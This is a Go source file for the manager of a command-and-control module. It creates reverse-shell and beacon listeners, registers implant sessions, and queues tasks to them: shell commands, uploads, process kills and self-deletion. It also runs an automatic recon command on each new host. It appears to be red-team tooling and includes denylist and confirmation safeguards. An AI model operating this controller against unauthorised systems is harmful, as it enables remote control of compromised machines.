package c2

import (
	"encoding/json"
	"errors"
	"fmt"
	"path/filepath"
	"regexp"
	"strings"
	"sync"
	"time"

	"github.com/Autumn-27/artex/db"
	"github.com/google/uuid"
)

// Manager is the C2 facade: the REST handlers and agent tools call it, never
// the listener implementations. It owns the DB handle, the event bus and the
// running-listener map, and re-arms listeners marked running at boot.
type Manager struct {
	dbb     DBC2
	logger  Logger
	bus     *EventBus
	storage string // large results (screenshots/downloads) land below this dir

	mu               sync.RWMutex
	runningListeners map[string]Listener
}

// DBC2 is the storage surface Manager needs — *db.DB satisfies it; tests can
// stub it.
type DBC2 interface {
	CreateC2Listener(l *db.C2Listener) error
	GetC2Listener(id string) (*db.C2Listener, error)
	ListC2Listeners() ([]*db.C2Listener, error)
	SetC2ListenerStatus(id, status, lastError string, startedAt *time.Time) error
	DeleteC2Listener(id string) error

	UpsertC2Session(s *db.C2Session) error
	GetC2Session(id string) (*db.C2Session, error)
	GetC2SessionByImplantUUID(uuid string) (*db.C2Session, error)
	ListC2Sessions(f db.ListC2SessionsFilter) ([]*db.C2Session, error)
	SetC2SessionStatus(id, status string) error
	SetC2SessionSleep(id string, sleepSeconds, jitterPercent int) error
	TouchC2Session(id, status string, t time.Time) error
	UpdateC2SessionNote(id, note string) error
	UpdateC2SessionInfo(id, username, hostname, osName, arch, externalIP string) error
	DeleteC2Session(id string) error
	PruneC2DeadSessions() (int64, error)

	CreateC2Task(t *db.C2Task) error
	GetC2Task(id string) (*db.C2Task, error)
	UpdateC2Task(id string, u db.C2TaskUpdate) (bool, error)
	PopQueuedC2Tasks(sessionID string, limit int) ([]*db.C2Task, error)
	ListC2Tasks(f db.ListC2TasksFilter) ([]*db.C2Task, error)
	CountC2Tasks(f db.ListC2TasksFilter) (int64, error)

	AppendC2Event(e *db.C2Event) error
	ListC2Events(limit int) ([]*db.C2Event, error)

	BindC2HTTPIdentity(listenerID, implantUUID, sessionToken string) (bool, error)
	VerifyC2HTTPIdentity(listenerID, implantUUID, sessionToken string) (bool, error)
}

var (
	resultBlobSuffixPattern = regexp.MustCompile(`^\.[A-Za-z0-9][A-Za-z0-9_-]{0,31}$`)
	uploadTaskIDPattern     = regexp.MustCompile(`^[A-Za-z0-9][A-Za-z0-9_-]{0,127}$`)
)

// NewManager creates the Manager. It starts nothing; call RestoreRunningListeners.
func NewManager(d DBC2, logger Logger, storageDir string) *Manager {
	if logger == nil {
		logger = nopLogger{}
	}
	if strings.TrimSpace(storageDir) == "" {
		storageDir = "tmp/c2"
	}
	return &Manager{
		dbb:              d,
		logger:           logger,
		bus:              NewEventBus(),
		runningListeners: make(map[string]Listener),
		storage:          storageDir,
	}
}

// DB exposes the storage surface to the listener implementations.
func (m *Manager) DB() DBC2 { return m.dbb }

// Logger exposes the module logger.
func (m *Manager) Logger() Logger { return m.logger }

// StorageDir is where result blobs land.
func (m *Manager) StorageDir() string { return m.storage }

// EventBus feeds the SSE endpoint.
func (m *Manager) EventBus() *EventBus { return m.bus }

// Close stops every running listener and shuts the bus down.
func (m *Manager) Close() {
	m.mu.Lock()
	listeners := make([]Listener, 0, len(m.runningListeners))
	for _, l := range m.runningListeners {
		listeners = append(listeners, l)
	}
	m.runningListeners = make(map[string]Listener)
	m.mu.Unlock()
	for _, l := range listeners {
		_ = l.Stop()
	}
	m.bus.Close()
}

// ---------------------------------------------------------------------------
// Listener lifecycle
// ---------------------------------------------------------------------------

// CreateListenerInput is the validated/trimmed creation payload.
type CreateListenerInput struct {
	Name          string
	Type          string
	BindHost      string
	BindPort      int
	Remark        string
	Config        *ListenerConfig
	CallbackHost  string
	CallbackPort  int
	CallbackScheme string
}

// CreateListener validates, generates keys and persists. It does not start.
func (m *Manager) CreateListener(in CreateListenerInput) (*db.C2Listener, error) {
	if strings.TrimSpace(in.Name) == "" {
		return nil, ErrInvalidInput
	}
	if !IsValidListenerType(in.Type) {
		return nil, ErrUnsupportedType
	}
	if err := SafeBindPort(in.BindPort); err != nil {
		return nil, &CommonError{Code: "invalid_port", Message: err.Error(), HTTP: 400}
	}
	bindHost := strings.TrimSpace(in.BindHost)
	if bindHost == "" {
		bindHost = "0.0.0.0" // ARTEX runs containerized: ports are mapped/filtered outside
	}
	cfg := &ListenerConfig{}
	if in.Config != nil {
		cp := *in.Config
		cfg = &cp
	}
	if ch := strings.TrimSpace(in.CallbackHost); ch != "" {
		isBeacon := strings.ToLower(strings.TrimSpace(in.Type)) != string(ListenerTypeTCPReverse)
		if IsCallbackURL(ch) {
			// full http(s):// URL: the CDN-fronted form, beacons only (tcp
			// one-liners dial a bare host:port).
			if !isBeacon {
				return nil, &CommonError{Code: "invalid_callback_host", Message: "tcp_reverse callback must be a bare host, not a URL", HTTP: 400}
			}
			if err := ValidateCallbackURL(ch); err != nil {
				return nil, &CommonError{Code: "invalid_callback_host", Message: err.Error(), HTTP: 400}
			}
		} else if err := ValidateBeaconDialHost(ch); err != nil {
			return nil, &CommonError{Code: "invalid_callback_host", Message: err.Error(), HTTP: 400}
		}
		cfg.CallbackHost = ch
	}
	if in.CallbackPort > 0 && in.CallbackPort <= 65535 {
		cfg.CallbackPort = in.CallbackPort
	}
	if s := strings.ToLower(strings.TrimSpace(in.CallbackScheme)); s == "http" || s == "https" {
		cfg.CallbackScheme = s
	}
	cfg.ApplyDefaults()
	// tcp_reverse has no CSB1 beacon server yet: rejecting classic shells
	// would leave the listener accepting nothing. Forced on for tcp only.
	if strings.ToLower(strings.TrimSpace(in.Type)) == string(ListenerTypeTCPReverse) {
		cfg.AllowLegacyShell = true
	}
	cfgJSON, err := json.Marshal(cfg)
	if err != nil {
		return nil, fmt.Errorf("marshal listener config: %w", err)
	}
	keyB64, err := GenerateAESKey()
	if err != nil {
		return nil, fmt.Errorf("generate key: %w", err)
	}
	tokenB64, err := GenerateImplantToken()
	if err != nil {
		return nil, fmt.Errorf("generate token: %w", err)
	}
	listener := &db.C2Listener{
		ID:            "l_" + strings.ReplaceAll(uuid.New().String(), "-", "")[:14],
		Name:          strings.TrimSpace(in.Name),
		Type:          strings.ToLower(strings.TrimSpace(in.Type)),
		BindHost:      bindHost,
		BindPort:      in.BindPort,
		EncryptionKey: keyB64,
		ImplantToken:  tokenB64,
		Status:        "stopped",
		ConfigJSON:    string(cfgJSON),
		Remark:        strings.TrimSpace(in.Remark),
		CreatedAt:     time.Now(),
	}
	if err := m.dbb.CreateC2Listener(listener); err != nil {
		return nil, err
	}
	m.publishEvent("info", "listener", "", "", fmt.Sprintf("listener %s created", listener.Name), map[string]interface{}{
		"listener_id": listener.ID,
		"type":        listener.Type,
	})
	return listener, nil
}

// StartListener boots a listener; idempotent-conflicting (running → 409).
func (m *Manager) StartListener(id string) (*db.C2Listener, error) {
	rec, err := m.dbb.GetC2Listener(id)
	if err != nil {
		return nil, err
	}
	if rec == nil {
		return nil, ErrListenerNotFound
	}
	m.mu.Lock()
	if _, ok := m.runningListeners[id]; ok {
		m.mu.Unlock()
		return rec, ErrListenerRunning
	}
	m.mu.Unlock()

	cfg := &ListenerConfig{}
	if rec.ConfigJSON != "" {
		_ = parseJSON(rec.ConfigJSON, cfg)
	}
	cfg.ApplyDefaults()

	// Work on a copy: callers sanitize rec before returning JSON; a shared
	// pointer would strip the running listener's key/token.
	listenerRec := *rec
	factory := factoryFor(rec.Type)
	if factory == nil {
		return nil, ErrUnsupportedType
	}
	inst, err := factory(ListenerCreationCtx{
		Listener: &listenerRec,
		Config:   cfg,
		Manager:  m,
		Logger:   childLogger{"[" + rec.ID + "]"},
	})
	if err != nil {
		return nil, err
	}
	if err := inst.Start(); err != nil {
		now := time.Now()
		_ = m.dbb.SetC2ListenerStatus(rec.ID, "error", err.Error(), &now)
		m.publishEvent("warn", "listener", "", "", fmt.Sprintf("listener %s failed to start: %v", rec.Name, err), map[string]interface{}{
			"listener_id": rec.ID,
		})
		return nil, err
	}
	m.mu.Lock()
	m.runningListeners[rec.ID] = inst
	m.mu.Unlock()
	now := time.Now()
	_ = m.dbb.SetC2ListenerStatus(rec.ID, "running", "", &now)
	rec.Status = "running"
	rec.StartedAt = &now
	rec.LastError = ""
	m.publishEvent("info", "listener", "", "", fmt.Sprintf("listener %s started", rec.Name), map[string]interface{}{
		"listener_id": rec.ID,
		"bind":        fmt.Sprintf("%s:%d", rec.BindHost, rec.BindPort),
	})
	return rec, nil
}

// StopListener halts a listener; stopped → 409.
func (m *Manager) StopListener(id string) error {
	m.mu.Lock()
	inst, ok := m.runningListeners[id]
	if ok {
		delete(m.runningListeners, id)
	}
	m.mu.Unlock()
	if !ok {
		return ErrListenerStopped
	}
	if err := inst.Stop(); err != nil {
		return err
	}
	_ = m.dbb.SetC2ListenerStatus(id, "stopped", "", nil)
	rec, _ := m.dbb.GetC2Listener(id)
	name := id
	if rec != nil {
		name = rec.Name
	}
	m.publishEvent("info", "listener", "", "", fmt.Sprintf("listener %s stopped", name), map[string]interface{}{
		"listener_id": id,
	})
	return nil
}

// DeleteListener stops (ignoring state) then removes; sessions/tasks cascade.
func (m *Manager) DeleteListener(id string) error {
	_ = m.StopListener(id)
	return m.dbb.DeleteC2Listener(id)
}

// IsListenerRunning is the in-memory truth (the DB status can lag a crash).
func (m *Manager) IsListenerRunning(id string) bool {
	m.mu.RLock()
	defer m.mu.RUnlock()
	_, ok := m.runningListeners[id]
	return ok
}

// RestoreRunningListeners re-arms listeners the DB says are running; failures
// flip to error and never block boot.
func (m *Manager) RestoreRunningListeners() {
	listeners, err := m.dbb.ListC2Listeners()
	if err != nil {
		m.logger.Warnf("restore c2 listeners: list failed: %v", err)
		return
	}
	for _, l := range listeners {
		if l.Status != "running" {
			continue
		}
		if _, err := m.StartListener(l.ID); err != nil && !errors.Is(err, ErrListenerRunning) {
			m.logger.Warnf("restore c2 listener %s failed: %v", l.ID, err)
		}
	}
}

// ---------------------------------------------------------------------------
// Session lifecycle
// ---------------------------------------------------------------------------

// IngestCheckIn is the implant registration/heartbeat entry: an existing
// implant_uuid refreshes its session, a new one creates it (and fires the
// first-seen event).
func (m *Manager) IngestCheckIn(listenerID string, req ImplantCheckInRequest) (*db.C2Session, error) {
	if strings.TrimSpace(req.ImplantUUID) == "" {
		return nil, ErrInvalidInput
	}
	existing, err := m.dbb.GetC2SessionByImplantUUID(req.ImplantUUID)
	if err != nil {
		return nil, err
	}
	if existing != nil && existing.ListenerID != listenerID {
		return nil, ErrAuthFailed
	}
	now := time.Now()
	isFirstSeen := existing == nil
	sessID := ""
	if existing != nil {
		sessID = existing.ID
	} else {
		sessID = "s_" + strings.ReplaceAll(uuid.New().String(), "-", "")[:14]
	}
	session := &db.C2Session{
		ID:            sessID,
		ListenerID:    listenerID,
		ImplantUUID:   req.ImplantUUID,
		Hostname:      req.Hostname,
		Username:      req.Username,
		OS:            strings.ToLower(req.OS),
		Arch:          strings.ToLower(req.Arch),
		PID:           req.PID,
		ProcessName:   req.ProcessName,
		IsAdmin:       req.IsAdmin,
		InternalIP:    req.InternalIP,
		ExternalIP:    req.ExternalIP,
		UserAgent:     req.UserAgent,
		SleepSeconds:  req.SleepSeconds,
		JitterPercent: req.JitterPercent,
		Status:        string(SessionActive),
		FirstSeenAt:   now,
		LastCheckIn:   now,
	}
	if len(req.Metadata) > 0 {
		session.Metadata = db.JSONMap(req.Metadata)
	}
	if existing != nil {
		// keep the operator-owned fields: first-seen, note, sleep/jitter
		session.FirstSeenAt = existing.FirstSeenAt
		session.SleepSeconds = existing.SleepSeconds
		session.JitterPercent = existing.JitterPercent
		session.Note = existing.Note
	}
	if err := m.dbb.UpsertC2Session(session); err != nil {
		return nil, err
	}
	if isFirstSeen {
		m.publishEvent("critical", "session", session.ID, "",
			fmt.Sprintf("new session: %s@%s (%s/%s)", session.Username, session.Hostname, session.OS, session.Arch),
			map[string]interface{}{
				"session_id":  session.ID,
				"listener_id": listenerID,
				"hostname":    session.Hostname,
				"os":          session.OS,
				"arch":        session.Arch,
				"internal_ip": session.InternalIP,
			})
		m.collectSessionInfo(session.ID)
	}
	// Regular heartbeats write last_check_in only — one audit row per beat
	// would drown both the table and the SSE stream.
	return session, nil
}

// MarkSessionDead flips a session to dead (watchdog / closed connection).
// A session the operator killed stays killed — a lingering connection close
// must not resurrect it as merely dead.
func (m *Manager) MarkSessionDead(sessionID string) error {
	if cur, err := m.dbb.GetC2Session(sessionID); err == nil && cur != nil && cur.Status == string(SessionKilled) {
		return nil
	}
	if err := m.dbb.SetC2SessionStatus(sessionID, string(SessionDead)); err != nil {
		return err
	}
	m.publishEvent("warn", "session", sessionID, "", "session offline (heartbeat timeout)", nil)
	return nil
}

// sysinfoCommand is the marker-delimited collector run on first check-in. POSIX
// only; on a Windows shell it just fails and the session keeps its check-in
// values. Markers make the output trivially parseable.
const sysinfoCommand = `echo C2SYS_U;id;echo C2SYS_H;hostname;echo C2SYS_O;uname -s;echo C2SYS_A;uname -m`

// sysinfoSource tags auto-collected identity tasks.
const sysinfoSource = "sysinfo"

// collectSessionInfo queues the identity collector for a fresh session.
func (m *Manager) collectSessionInfo(sessionID string) {
	_, err := m.EnqueueTask(EnqueueTaskInput{
		SessionID: sessionID,
		TaskType:  TaskTypeExec,
		Payload:   map[string]interface{}{"command": sysinfoCommand, "timeout_seconds": float64(30)},
		Source:    sysinfoSource,
	})
	if err != nil {
		m.logger.Warnf("queue sysinfo for %s failed: %v", sessionID, err)
	}
}

// parseSysinfoOutput extracts username/hostname/os/arch from the collector's
// marker-delimited output. Empty string = not found (kept as-is upstream).
func parseSysinfoOutput(out string) (username, hostname, osName, arch string) {
	lines := strings.Split(strings.TrimSpace(out), "\n")
	get := func(marker string) string {
		for i, l := range lines {
			if strings.TrimSpace(l) == marker {
				for j := i + 1; j < len(lines); j++ {
					if v := strings.TrimSpace(lines[j]); v != "" {
						return v
					}
				}
			}
		}
		return ""
	}
	if idLine := get("C2SYS_U"); idLine != "" {
		if mm := sysinfoUserRe.FindStringSubmatch(idLine); mm != nil {
			username = mm[1]
		}
	}
	hostname = get("C2SYS_H")
	osName = strings.ToLower(get("C2SYS_O"))
	arch = strings.ToLower(get("C2SYS_A"))
	return
}

var sysinfoUserRe = regexp.MustCompile(`uid=[0-9]+\(([^)]+)\)`)

// SetSessionNote stores the operator note (main business / context).
func (m *Manager) SetSessionNote(sessionID, note string) error {
	return m.dbb.UpdateC2SessionNote(sessionID, note)
}

// SetSessionSleep stores the desired poll cadence; HTTP beacons pick it up as
// next_sleep on the following check-in.
func (m *Manager) SetSessionSleep(sessionID string, sleepSeconds, jitterPercent int) error {
	if sleepSeconds < 1 {
		sleepSeconds = 1
	}
	if jitterPercent < 0 {
		jitterPercent = 0
	}
	if jitterPercent > 100 {
		jitterPercent = 100
	}
	if err := m.dbb.SetC2SessionSleep(sessionID, sleepSeconds, jitterPercent); err != nil {
		return err
	}
	m.publishEvent("info", "session", sessionID, "", fmt.Sprintf("sleep updated: %ds (jitter %d%%)", sleepSeconds, jitterPercent), nil)
	return nil
}

// KillSession marks the session killed and tells the implant to exit. The
// connection dropping afterwards cannot un-kill it (MarkSessionDead guards).
func (m *Manager) KillSession(sessionID string) error {
	if cur, err := m.dbb.GetC2Session(sessionID); err != nil || cur == nil {
		return ErrSessionNotFound
	}
	if _, err := m.EnqueueTask(EnqueueTaskInput{
		SessionID: sessionID,
		TaskType:  TaskTypeExit,
		Payload:   map[string]interface{}{},
		Source:    "manual",
	}); err != nil {
		m.logger.Warnf("kill: exit task for %s failed: %v", sessionID, err)
	}
	if err := m.dbb.SetC2SessionStatus(sessionID, string(SessionKilled)); err != nil {
		return err
	}
	m.publishEvent("warn", "session", sessionID, "", "session killed by operator", nil)
	return nil
}

// DeleteSession removes a session and its tasks outright.
func (m *Manager) DeleteSession(sessionID string) error {
	return m.dbb.DeleteC2Session(sessionID)
}

// PruneDeadSessions removes every dead/killed session; returns the count.
func (m *Manager) PruneDeadSessions() (int64, error) {
	return m.dbb.PruneC2DeadSessions()
}

// ---------------------------------------------------------------------------
// Task lifecycle
// ---------------------------------------------------------------------------

// EnqueueTaskInput is the task-creation payload.
type EnqueueTaskInput struct {
	SessionID string
	TaskType  TaskType
	Payload   map[string]interface{}
	Source    string // manual|ai|api
	// BypassDangerous admits a dangerous task type (kill_proc/upload/
	// self_delete). Only the REST layer sets it, after the operator confirmed
	// explicitly — the agent tool path never sets it.
	BypassDangerous bool
}

// EnqueueTask queues a task for dispatch when the implant next fetches.
// OPSEC: exec/shell commands are matched against the listener's
// command_deny_regex before insertion; dangerous task types are refused in
// phase 1 (they arrive with the phase-2 approval wiring).
func (m *Manager) EnqueueTask(in EnqueueTaskInput) (*db.C2Task, error) {
	if strings.TrimSpace(in.SessionID) == "" {
		return nil, ErrInvalidInput
	}
	if IsDangerousTaskType(in.TaskType) && !in.BypassDangerous {
		return nil, &CommonError{Code: "dangerous_task", Message: "task type requires explicit confirmation; resend with confirm=true", HTTP: 403}
	}
	// Upload payloads ride the task row + a synthesized shell command: cap the
	// base64 content so one task stays within sane row/write sizes (~512 KiB binary).
	if in.TaskType == TaskTypeUpload {
		if c, _ := in.Payload["content_b64"].(string); len(c) > 700000 {
			return nil, &CommonError{Code: "payload_too_large", Message: "upload content exceeds 512 KiB; use the HTTP upload endpoint for larger files", HTTP: 413}
		}
	}
	session, err := m.dbb.GetC2Session(in.SessionID)
	if err != nil {
		return nil, err
	}
	if session == nil {
		return nil, ErrSessionNotFound
	}
	if session.Status == string(SessionDead) || session.Status == string(SessionKilled) {
		return nil, &CommonError{Code: "session_inactive", Message: "session is offline", HTTP: 409}
	}

	// OPSEC: listener command denylist.
	if in.TaskType == TaskTypeExec || in.TaskType == TaskTypeShell {
		cmd, _ := in.Payload["command"].(string)
		if cmd != "" {
			if cfg := m.getListenerConfig(session.ListenerID); cfg != nil {
				for _, pattern := range cfg.CommandDenyRegex {
					re, err := regexp.Compile(pattern)
					if err != nil {
						m.logger.Warnf("invalid command_deny_regex %q: %v", pattern, err)
						continue
					}
					if re.MatchString(cmd) {
						return nil, &CommonError{
							Code:    "command_denied",
							Message: fmt.Sprintf("command denied by OPSEC rule (matched: %s)", pattern),
							HTTP:    403,
						}
					}
				}
			}
		}
	}

	// OPSEC: per-session concurrency cap.
	if cfg := m.getListenerConfig(session.ListenerID); cfg != nil && cfg.MaxConcurrentTasks > 0 {
		var concurrent int64
		for _, status := range []string{string(TaskQueued), string(TaskSent)} {
			n, err := m.dbb.CountC2Tasks(db.ListC2TasksFilter{SessionID: in.SessionID, Status: status})
			if err != nil {
				return nil, err
			}
			concurrent += n
		}
		if concurrent >= int64(cfg.MaxConcurrentTasks) {
			return nil, &CommonError{
				Code:    "concurrent_limit",
				Message: fmt.Sprintf("session already has %d queued/sent tasks (cap %d)", concurrent, cfg.MaxConcurrentTasks),
				HTTP:    429,
			}
		}
	}

	task := &db.C2Task{
		ID:        "t_" + strings.ReplaceAll(uuid.New().String(), "-", "")[:14],
		SessionID: in.SessionID,
		TaskType:  string(in.TaskType),
		Status:    string(TaskQueued),
		Source:    strOr(in.Source, "manual"),
		CreatedAt: time.Now(),
	}
	if len(in.Payload) > 0 {
		task.Payload = db.JSONMap(in.Payload)
	}
	if err := m.dbb.CreateC2Task(task); err != nil {
		return nil, err
	}
	m.publishEvent("info", "task", in.SessionID, task.ID, fmt.Sprintf("task queued: %s", in.TaskType), map[string]interface{}{
		"task_id":   task.ID,
		"task_type": in.TaskType,
		"source":    task.Source,
	})
	return task, nil
}

// RunTaskSync enqueues a task and blocks until it reaches a terminal state or
// the timeout fires (then it is cancelled). This is the operator-UI helper:
// one call = command + result. Beacons poll every sleep interval, so the
// practical floor is one beacon cycle (~5s on defaults).
func (m *Manager) RunTaskSync(sessionID string, t TaskType, payload map[string]interface{}, timeout time.Duration) (*db.C2Task, error) {
	if timeout <= 0 {
		timeout = 60 * time.Second
	}
	task, err := m.EnqueueTask(EnqueueTaskInput{SessionID: sessionID, TaskType: t, Payload: payload, Source: "api"})
	if err != nil {
		return nil, err
	}
	deadline := time.Now().Add(timeout)
	for {
		cur, err := m.dbb.GetC2Task(task.ID)
		if err != nil {
			return nil, err
		}
		if cur == nil {
			return nil, ErrTaskNotFound
		}
		if cur.Status == string(TaskSuccess) || cur.Status == string(TaskFailed) || cur.Status == string(TaskCancelled) {
			return cur, nil
		}
		if time.Now().After(deadline) {
			_ = m.CancelTask(task.ID)
			return nil, &CommonError{Code: "task_timeout", Message: "target did not answer in time (session asleep or offline)", HTTP: 504}
		}
		time.Sleep(500 * time.Millisecond)
	}
}

// CancelTask cancels a still-queued/sent task.
func (m *Manager) CancelTask(taskID string) error {
	t, err := m.dbb.GetC2Task(taskID)
	if err != nil {
		return err
	}
	if t == nil {
		return ErrTaskNotFound
	}
	if t.Status != string(TaskQueued) && t.Status != string(TaskSent) {
		return &CommonError{Code: "task_running", Message: "task already executing", HTTP: 409}
	}
	cancelled := string(TaskCancelled)
	now := time.Now()
	if _, err := m.dbb.UpdateC2Task(taskID, db.C2TaskUpdate{ExpectedStatus: &t.Status, Status: &cancelled, CompletedAt: &now}); err != nil {
		return err
	}
	m.publishEvent("info", "task", t.SessionID, taskID, "task cancelled", nil)
	return nil
}

// PopTasksForBeacon claims queued tasks for dispatch. The tcp_reverse listener
// works over one persistent connection, so it gets strict serialization:
// nothing new pops while a task is sent/running, and limit collapses to 1.
func (m *Manager) PopTasksForBeacon(sessionID string, limit int) ([]TaskEnvelope, error) {
	session, err := m.dbb.GetC2Session(sessionID)
	if err != nil {
		return nil, err
	}
	if session != nil {
		listener, err := m.dbb.GetC2Listener(session.ListenerID)
		if err != nil {
			return nil, err
		}
		if listener != nil && listener.Type == string(ListenerTypeTCPReverse) {
			for _, status := range []string{string(TaskSent), string(TaskRunning)} {
				count, err := m.dbb.CountC2Tasks(db.ListC2TasksFilter{SessionID: sessionID, Status: status})
				if err != nil {
					return nil, err
				}
				if count > 0 {
					return []TaskEnvelope{}, nil
				}
			}
			limit = 1
		}
	}
	tasks, err := m.dbb.PopQueuedC2Tasks(sessionID, limit)
	if err != nil {
		return nil, err
	}
	out := make([]TaskEnvelope, 0, len(tasks))
	for _, t := range tasks {
		var payload map[string]interface{}
		if len(t.Payload) > 0 {
			payload = map[string]interface{}(t.Payload)
		}
		out = append(out, TaskEnvelope{TaskID: t.ID, TaskType: t.TaskType, Payload: payload})
	}
	return out, nil
}

// IngestTaskResultFromListener verifies transport-established ownership
// before accepting a result: the task's session must belong to this listener,
// and (when given) to the session the transport authenticated.
func (m *Manager) IngestTaskResultFromListener(listenerID string, report TaskResultReport) error {
	if listenerID == "" {
		return ErrAuthFailed
	}
	task, err := m.dbb.GetC2Task(report.TaskID)
	if err != nil {
		return err
	}
	if task == nil {
		return ErrTaskNotFound
	}
	session, err := m.dbb.GetC2Session(task.SessionID)
	if err != nil {
		return err
	}
	if session == nil || session.ListenerID != listenerID {
		return ErrAuthFailed
	}
	return m.IngestTaskResult(report)
}

// IngestTaskResult accepts an implant's result report (transport-agnostic).
func (m *Manager) IngestTaskResult(report TaskResultReport) error {
	if strings.TrimSpace(report.TaskID) == "" {
		return ErrInvalidInput
	}
	t, err := m.dbb.GetC2Task(report.TaskID)
	if err != nil {
		return err
	}
	if t == nil {
		return ErrTaskNotFound
	}
	if t.Status == string(TaskCancelled) || t.Status == string(TaskSuccess) || t.Status == string(TaskFailed) {
		return nil // late duplicate — already terminal
	}

	startedAt := time.Unix(0, report.StartedAt*int64(time.Millisecond))
	endedAt := time.Unix(0, report.EndedAt*int64(time.Millisecond))
	if report.StartedAt == 0 {
		startedAt = time.Now()
	}
	if report.EndedAt == 0 {
		endedAt = time.Now()
	}

	status := string(TaskSuccess)
	if !report.Success {
		status = string(TaskFailed)
	}
	duration := endedAt.Sub(startedAt).Milliseconds()

	sessionOS := ""
	if sess, serr := m.dbb.GetC2Session(t.SessionID); serr == nil && sess != nil {
		sessionOS = sess.OS
	}
	resultText := ResolveTaskResultText(report.Output, report.OutputB64, sessionOS)
	errText := ResolveTaskResultText(report.Error, report.ErrorB64, sessionOS)

	upd := db.C2TaskUpdate{
		ExpectedStatus: &t.Status,
		Status:         &status,
		ResultText:     &resultText,
		Error:          &errText,
		StartedAt:      &startedAt,
		CompletedAt:    &endedAt,
		DurationMS:     &duration,
	}
	if len(report.BlobBase64) > 0 {
		blobPath, err := m.saveResultBlob(t.ID, report.BlobBase64, report.BlobSuffix)
		if err == nil {
			upd.ResultBlobPath = &blobPath
		} else {
			m.logger.Warnf("result blob save failed (task %s): %v", t.ID, err)
		}
	}
	if _, err := m.dbb.UpdateC2Task(t.ID, upd); err != nil {
		return err
	}
	t.Status = status
	t.ResultText = resultText
	t.Error = errText

	// auto-collected identity: parse + backfill the session row
	if t.Source == sysinfoSource && report.Success {
		if username, hostname, osName, arch := parseSysinfoResultText(resultText); username != "" || hostname != "" || osName != "" || arch != "" {
			extIP := ""
			if sess, serr := m.dbb.GetC2Session(t.SessionID); serr == nil && sess != nil {
				extIP = sess.ExternalIP
			}
			if err := m.dbb.UpdateC2SessionInfo(t.SessionID, username, hostname, osName, arch, extIP); err == nil {
				m.publishEvent("info", "session", t.SessionID, t.ID,
					fmt.Sprintf("session info collected: %s@%s (%s/%s)", username, hostname, osName, arch), nil)
			}
		}
	}

	level, msg := "info", fmt.Sprintf("task done: %s", t.TaskType)
	if !report.Success {
		level = "warn"
		msg = fmt.Sprintf("task failed: %s (%s)", t.TaskType, report.Error)
	}
	m.publishEvent(level, "task", t.SessionID, t.ID, msg, map[string]interface{}{
		"task_id":   t.ID,
		"task_type": t.TaskType,
		"duration":  duration,
	})
	return nil
}

func (m *Manager) saveResultBlob(taskID, b64Content, suffix string) (string, error) {
	taskID = strings.TrimSpace(taskID)
	if taskID == "" || taskID == "." || taskID == ".." || strings.ContainsAny(taskID, `/\`) {
		return "", fmt.Errorf("invalid task_id")
	}
	suffix, err := normalizeResultBlobSuffix(suffix)
	if err != nil {
		return "", err
	}
	dir := filepath.Join(m.storage, "results")
	if err := osMkdirAll(dir, 0o755); err != nil {
		return "", err
	}
	path := filepath.Join(dir, taskID+suffix)
	if err := ensurePathInDir(dir, path); err != nil {
		return "", err
	}
	data, err := base64Decode(b64Content)
	if err != nil {
		return "", err
	}
	if err := osWriteFile(path, data, 0o644); err != nil {
		return "", err
	}
	return path, nil
}

func normalizeResultBlobSuffix(suffix string) (string, error) {
	suffix = strings.TrimSpace(suffix)
	if suffix == "" {
		return ".bin", nil
	}
	if !strings.HasPrefix(suffix, ".") {
		suffix = "." + suffix
	}
	if !resultBlobSuffixPattern.MatchString(suffix) {
		return "", fmt.Errorf("invalid blob suffix")
	}
	return suffix, nil
}

// uploadPathForTask resolves the implant-upload destination for a task id
// (storage/uploads/<task>.bin), refusing ids that could escape the directory.
func uploadPathForTask(storageDir, taskID string) (dir, path string, err error) {
	taskID = strings.TrimSpace(taskID)
	if !uploadTaskIDPattern.MatchString(taskID) {
		return "", "", fmt.Errorf("invalid task_id")
	}
	dir = filepath.Join(storageDir, "uploads")
	path = filepath.Join(dir, taskID+".bin")
	if err := ensurePathInDir(dir, path); err != nil {
		return "", "", err
	}
	return dir, path, nil
}

func ensurePathInDir(dir, path string) error {
	absDir, err := filepath.Abs(dir)
	if err != nil {
		return err
	}
	absPath, err := filepath.Abs(path)
	if err != nil {
		return err
	}
	rel, err := filepath.Rel(absDir, absPath)
	if err != nil {
		return err
	}
	if rel == "." || strings.HasPrefix(rel, ".."+string(filepath.Separator)) || rel == ".." || filepath.IsAbs(rel) {
		return fmt.Errorf("path escapes result directory")
	}
	return nil
}

// ---------------------------------------------------------------------------
// Events
// ---------------------------------------------------------------------------

// publishEvent writes the audit row and fans it out on the bus.
func (m *Manager) publishEvent(level, category, sessionID, taskID, message string, data map[string]interface{}) {
	id := "e_" + strings.ReplaceAll(uuid.New().String(), "-", "")[:14]
	now := time.Now()
	if err := m.dbb.AppendC2Event(&db.C2Event{
		ID:        id,
		Level:     level,
		Category:  category,
		SessionID: sessionID,
		TaskID:    taskID,
		Message:   message,
		CreatedAt: now,
		Data:      db.JSONMap(data),
	}); err != nil {
		m.logger.Warnf("write c2 event failed (%s): %v", category, err)
	}
	m.bus.Publish(&Event{
		ID:        id,
		Level:     level,
		Category:  category,
		SessionID: sessionID,
		TaskID:    taskID,
		Message:   message,
		Data:      data,
		CreatedAt: now,
	})
}

// ---------------------------------------------------------------------------
// helpers
// ---------------------------------------------------------------------------

// parseSysinfoResultText normalizes then parses collector output.
func parseSysinfoResultText(s string) (string, string, string, string) {
	return parseSysinfoOutput(s)
}

func strOr(s, def string) string {
	if strings.TrimSpace(s) == "" {
		return def
	}
	return s
}

// getListenerConfig loads + parses a listener's config JSON.
func (m *Manager) getListenerConfig(listenerID string) *ListenerConfig {
	listener, err := m.dbb.GetC2Listener(listenerID)
	if err != nil || listener == nil {
		return nil
	}
	cfg := &ListenerConfig{}
	if listener.ConfigJSON != "" && listener.ConfigJSON != "{}" {
		_ = parseJSON(listener.ConfigJSON, cfg)
	}
	return cfg
}
